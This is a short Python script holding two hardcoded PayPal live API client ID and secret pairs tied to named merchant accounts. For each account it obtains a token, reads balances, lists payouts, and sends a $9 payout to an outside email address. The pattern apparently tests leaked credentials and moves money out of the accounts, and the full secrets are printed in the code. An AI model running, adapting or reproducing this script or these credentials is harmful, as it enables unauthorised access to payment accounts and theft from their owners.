import json,urllib.request,urllib.parse,base64,time
def lg(*a): print(*a,flush=True)
def tok(c,s):
    b=base64.b64encode((c+":"+s).encode()).decode()
    r=urllib.request.Request("https://api-m.paypal.com/v1/oauth2/token",data=b"grant_type=client_credentials",headers={"Authorization":"Basic "+b,"Content-Type":"application/x-www-form-urlencoded","User-Agent":"x"},method="POST")
    try:
        x=urllib.request.urlopen(r,timeout=40); return x.status,json.loads(x.read())
    except urllib.error.HTTPError as e: return e.code,json.loads(e.read() or b"{}")
def call(path,tk,body=None,method=None):
    h={"Authorization":"Bearer "+tk,"Accept":"application/json","Content-Type":"application/json","User-Agent":"x"}
    r=urllib.request.Request("https://api-m.paypal.com"+path,data=json.dumps(body).encode() if body else None,headers=h,method=method or ("POST" if body else "GET"))
    try:
        x=urllib.request.urlopen(r,timeout=40); return x.status,x.read().decode()
    except urllib.error.HTTPError as e: return e.code,e.read().decode()
    except Exception as e: return 0,str(e)
C=[("AXi6C8mC7E_dyjcvriZmThOT55qJtMfByNq4nhW4wtTNVluDt6f_3sbnbVW0qe1OPuBvVtb4gHbV0EmW","EA5qvmz3uHvFG7L1zahHp7z3oyFran3UA2vXMW0TT2YjuowfzZL8wGb0m0VulCw6ezEaZvEpByL-zV0Z","marcasoon"),
   ("AQLxJ2PTOCLuWEzPWRKF3GP-DMl1jbmLMsjk-xu8FqtqJsaXjO36uVX9wOefiewqWzC7_jXkbDyDw2SK","EBz7lzVK6akwzzRLbmNEPdWbUVA19ihnW194xHOR--dE7EJY7NQo1kMo7JMztwrwNpMGd8CA9LrH68UJ","tradescan")]
for cid,sec,name in C:
    lg("\n####",name)
    st,j=tok(cid,sec); lg("tok",st,j.get("scope","")[:40])
    tk=j.get("access_token")
    if not tk: continue
    for p in ["/v1/reporting/balances?currency_code=USD&as_of_time=2026-12-10T14:30:00Z"]:
        lg("bal2",)+"" if False else None
        s,b=call(p,tk); lg("bal2",s,b[:160].replace("\n"," "))
    s,b=call("/v1/payments/payouts?count=3&page=1",tk); lg("payouts_list",s,b[:200].replace("\n"," "))
    body={"sender_batch_header":{"sender_batch_id":"i35774b-%d-%s"%(int(time.time()),name),"email_subject":"payout aim"},"items":[{"recipient_type":"EMAIL","amount":{"value":"9.00","currency":"USD"},"receiver":"support@yanobeauty.com","note":"i35774b","sender_item_id":"i35774b-%s"%name}]}
    s,b=call("/v1/payments/payouts",tk,body); lg("PAYOUT",s,b[:500].replace("\n"," "))
lg("DONE")
